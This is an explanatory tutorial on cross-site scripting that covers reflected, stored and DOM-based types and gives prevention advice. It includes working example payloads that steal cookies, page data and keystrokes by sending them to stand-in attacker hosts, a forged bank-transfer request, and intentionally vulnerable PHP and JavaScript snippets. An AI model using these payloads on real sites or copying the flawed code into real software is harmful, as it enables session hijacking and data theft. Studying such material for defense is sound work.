# XSS (Cross-Site Scripting) 

## Table of Contents
1. [What is XSS?](#what-is-xss)
2. [Core Concept](#core-concept)
3. [Main Types of XSS](#main-types-of-xss)
4. [Why Use XSS?](#why-use-xss)
5. [Attack Scenarios](#attack-scenarios)
6. [Detection & Prevention](#detection--prevention)

---

## What is XSS?

**XSS (Cross-Site Scripting)** is a security vulnerability that allows attackers to inject malicious JavaScript code into a web page. This code executes in the victim's browser with the same privileges as the legitimate web application, making it one of the most dangerous and common web vulnerabilities.

### Key Characteristics:
- **Client-side execution**: Code runs in the victim's browser, not on the server
- **Persistent threat**: Can steal sensitive data, compromise sessions, or perform unauthorized actions
- **Wide impact**: Affects any user who loads the compromised page
- **OWASP Top 10**: Consistently ranked among the top web vulnerabilities

---

## Core Concept

When a web application fails to properly sanitize user input before displaying it on a page, an attacker can inject arbitrary JavaScript code. Here's the flow:

```
Attacker → Injects malicious script → Web Application → Browser executes → Data stolen
```

### Simple Example:
```javascript
// Vulnerable code (PHP)
<?php
  $userInput = $_GET['name'];
  echo "Hello " . $userInput;  // No sanitization!
?>

// Attacker crafts URL:
// http://target.com/page.php?name=<script>alert('XSS')</script>

// Result: Browser executes the script when page loads
```

---

## Main Types of XSS

XSS attacks are classified into three primary categories based on how the payload is delivered and executed:

### 1. **Reflected XSS** (Non-Persistent)

#### Definition:
Reflected XSS occurs when malicious code is reflected back to the user through the server response without being stored. The attack requires the victim to visit a specially crafted URL.

#### Characteristics:
- ❌ **Not stored** in the database or server
- ⚡ **Single-use** attack (only affects users who click the malicious link)
- 🔗 Requires **URL manipulation**
- 📊 Often found in search parameters, error messages, or user input fields

#### Example:
```
URL: http://target.com/search.php?q=<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script>

Flow:
1. Attacker sends this URL to victim (via email, social media, etc.)
2. Victim clicks the link
3. Server reflects the input in the response without sanitizing
4. Browser executes the script
5. Victim's cookies are sent to attacker's server
```

#### Vulnerable Code Example:
```php
<?php
  $search = $_GET['q'];
  echo "Search results for: " . $search;
?>
```

#### Attack Vector:
```html
<!-- Victim receives this in an email -->
<a href="http://target.com/search.php?q=<img src=x onerror=alert('XSS')>">
  Click here for free gift!
</a>
```

---

### 2. **Stored XSS** (Persistent)

#### Definition:
Stored XSS occurs when malicious code is **permanently stored** on the server (in a database, file, or cache). The payload executes every time the page is accessed, affecting all users who view that content.

#### Characteristics:
- ✅ **Stored in database** or server-side storage
- 🔄 **Persistent threat** - executes for all users indefinitely
- 🎯 **High impact** - no user interaction needed after initial injection
- 👥 Can affect **multiple users simultaneously**

#### Example Scenario:
```
1. Attacker posts comment on blog: <script>steal_session();</script>
2. Comment is stored in database (due to poor validation)
3. Every time ANY user loads that blog post, the script executes
4. All users' sessions/cookies are compromised
```

#### Vulnerable Code Example:
```php
<?php
  // Get user comment without sanitization
  $comment = $_POST['comment'];
  
  // Store directly in database
  $db->insert('comments', ['text' => $comment]);
  
  // Display on page
  echo "Comment: " . $comment;  // Vulnerable!
?>
```

#### Attack Payload:
```html
<!-- Attacker submits this as a comment -->
<img src=x onerror="
  new Image().src='http://attacker.com/log.php?cookie='+document.cookie;
">

<!-- Now every user who loads this page gets compromised -->
```

#### Real-World Impact:
- **Credential theft**: Steal login credentials
- **Session hijacking**: Compromise user sessions
- **Malware distribution**: Inject malicious content
- **Defacement**: Modify page appearance for all users
- **Phishing**: Inject fake login forms

---

### 3. **DOM-Based XSS** (Client-Side)

#### Definition:
DOM-based XSS occurs **entirely on the client-side**. The payload is never sent to the server; instead, vulnerable client-side JavaScript processes user input unsafely. This makes it invisible to server-side security mechanisms.

#### Characteristics:
- 🚫 **No server involvement** - payload never reaches the backend
- 📵 **No logs** - server-side audit logs won't detect it
- 🛡️ **Server-side protections are useless** - the attack bypasses them entirely
- 🔧 Vulnerability exists in **client-side JavaScript code**
- 🔍 **Harder to detect** - no HTTP request with malicious payload

#### Example Scenario:
```javascript
// Vulnerable JavaScript code
var userInput = location.hash.substring(1);  // Gets input from URL hash
document.getElementById('output').innerHTML = userInput;  // Directly sets HTML

// Attacker crafts URL:
// http://target.com/page.html#<img src=x onerror=alert('DOM XSS')>

// When page loads, the script executes because innerHTML parses HTML
```

#### How It Works:
```
URL: http://target.com/#<script>alert('XSS')</script>

1. Browser loads page
2. Client-side JS reads the hash (#<script>...)
3. Hash is never sent to server
4. Browser directly executes the JavaScript
5. Server has NO log of this attack
```

#### Vulnerable Code Example:
```javascript
// Vulnerable: Using innerHTML with user input
function displayName() {
  var name = window.location.hash.substring(1);
  document.getElementById('greeting').innerHTML = "Welcome " + name;
}

// Dangerous sources: location.hash, document.URL, document.referrer
// Dangerous sinks: innerHTML, eval(), setTimeout(), setInterval()
```

#### Safe Alternative:
```javascript
// Safe: Using textContent instead of innerHTML
function displayName() {
  var name = window.location.hash.substring(1);
  document.getElementById('greeting').textContent = "Welcome " + name;
}

// textContent treats input as plain text, not HTML
```

---

## Comparison Table

| Feature | Reflected | Stored | DOM-Based |
|---------|-----------|--------|-----------|
| **Storage** | Not stored | Stored in DB | Client-side only |
| **Persistence** | One-time attack | Persistent | One-time |
| **Server Log** | ✅ Yes | ✅ Yes | ❌ No |
| **User Interaction** | Required | Not required | Not required |
| **Affected Users** | Only those who click link | All users | Only those who visit URL |
| **Detection Difficulty** | Easy | Medium | Hard |
| **Server-side Protection** | Effective | Effective | Ineffective |

---

## Why Use XSS?

XSS attacks enable attackers to perform various malicious actions:

### 1. **Steal Cookies & Session Tokens**
```javascript
// Exfiltrate cookies to attacker's server
new Image().src = 'http://attacker.com/log.php?cookie=' + document.cookie;

// Attacker can then hijack the user's session
```

#### Impact:
- Impersonate the victim
- Access their account without credentials
- Perform actions as the victim (transfer funds, change passwords, etc.)

---

### 2. **Steal Sensitive Information**
```javascript
// Capture sensitive data from the page
var sensitiveData = document.body.innerText;
fetch('http://attacker.com/exfiltrate', {
  method: 'POST',
  body: JSON.stringify({ data: sensitiveData })
});

// Can steal:
// - Personal information (PII)
// - Financial data
// - Medical records
// - Credentials
// - Form data
```

---

### 3. **Perform Actions on Behalf of User**

Attackers can force the victim's browser to perform authenticated actions:

```javascript
// Transfer funds from victim's bank account
fetch('https://victim-bank.com/transfer', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    to: 'attacker-account',
    amount: '10000'
  })
  // Request includes victim's cookies, so bank thinks it's legitimate
});

// Other examples:
// - Change password
// - Delete data
// - Send emails
// - Modify profile information
// - Post content on behalf of user
```

---

### 4. **Redirect Users to Malicious Websites**
```javascript
// Phishing attack
window.location = 'http://attacker.com/fake-login';  // Redirect to fake site

// Malware distribution
window.location = 'http://malware-site.com/download.exe';
```

---

### 5. **Inject Keylogger**
```javascript
// Capture everything the victim types
document.addEventListener('keydown', function(e) {
  fetch('http://attacker.com/log', {
    method: 'POST',
    body: String.fromCharCode(e.keyCode)
  });
});

// Captures passwords, search queries, private messages, etc.
```

---

### 6. **Deploy Malware or Browser-Hijacking Tools**
```javascript
// Install malicious browser extensions
// Redirect DNS queries
// Modify proxy settings
// Install rootkits (on systems with script execution privileges)
```

---

### 7. **Defacement & Reputation Damage**
```javascript
// Modify page content visible to all users
document.body.innerHTML = '<h1>This site is hacked!</h1>';

// Add embarrassing content
// Change logos and branding
// Display political/protest messages
```

---

## Attack Scenarios

### Scenario 1: Reflected XSS on Search Feature
```
Victim: Normal user browsing a website
Attacker: Sends URL via email
URL: http://shop.com/search?q=<img src=x onerror="fetch('http://evil.com/steal?cookie='+document.cookie)">

Result: Victim's session cookies stolen, attacker hijacks account
```

### Scenario 2: Stored XSS on Social Media
```
Attacker: Posts comment with payload: <script src="http://evil.com/malware.js"></script>
Result: Every user who loads the post gets malware injected
Impact: Widespread infection affecting thousands of users
```

### Scenario 3: DOM-Based XSS in Single-Page Application
```
Attacker: Sends link: http://app.com/profile#<img src=x onerror="stealData()">
Result: Client-side JavaScript processes hash without sanitization
Impact: User data exfiltrated, no server logs to investigate
```

---

## Detection & Prevention

### Input Validation (Server-Side)
```php
// Whitelist approach - only allow expected characters
$username = preg_replace('/[^a-zA-Z0-9_-]/', '', $_GET['username']);

// Reject clearly malicious patterns
if (strpos($input, '<script>') !== false) {
  die('Invalid input');
}
```

### Output Encoding
```php
// Encode special characters for safe display
$safeOutput = htmlspecialchars($userInput, ENT_QUOTES, 'UTF-8');
echo "Hello " . $safeOutput;

// Converts: <script> → &lt;script&gt;
```

### Content Security Policy (CSP)
```html
<!-- Only allow scripts from trusted sources -->
<meta http-equiv="Content-Security-Policy" 
      content="script-src 'self' https://trusted-cdn.com">

<!-- Prevents inline scripts from executing -->
```

### Security Headers
```
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
```

### Safe DOM Methods
```javascript
// ❌ Dangerous
document.getElementById('output').innerHTML = userInput;

// ✅ Safe
document.getElementById('output').textContent = userInput;
document.getElementById('output').innerText = userInput;
```

### Use Security Libraries
```javascript
// DOMPurify library
var clean = DOMPurify.sanitize(userInput);

// OWASP libraries for encoding
```

---

## Summary

| Aspect | Key Takeaway |
|--------|--------------|
| **What** | JavaScript code injection into web pages |
| **Types** | Reflected (non-persistent), Stored (persistent), DOM-based (client-side) |
| **Impact** | Session hijacking, credential theft, malware, defacement |
| **Prevention** | Input validation, output encoding, CSP, secure coding practices |
| **Severity** | CRITICAL - OWASP Top 10 |

---

## Resources for Further Learning

- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [PortSwigger Web Security Academy - XSS](https://portswigger.net/web-security/cross-site-scripting)
- [HackTheBox - Web Exploitation Labs](https://www.hackthebox.com/)
- [OWASP Top 10 - A3:2021 Injection](https://owasp.org/Top10/A03_2021-Injection/)

---
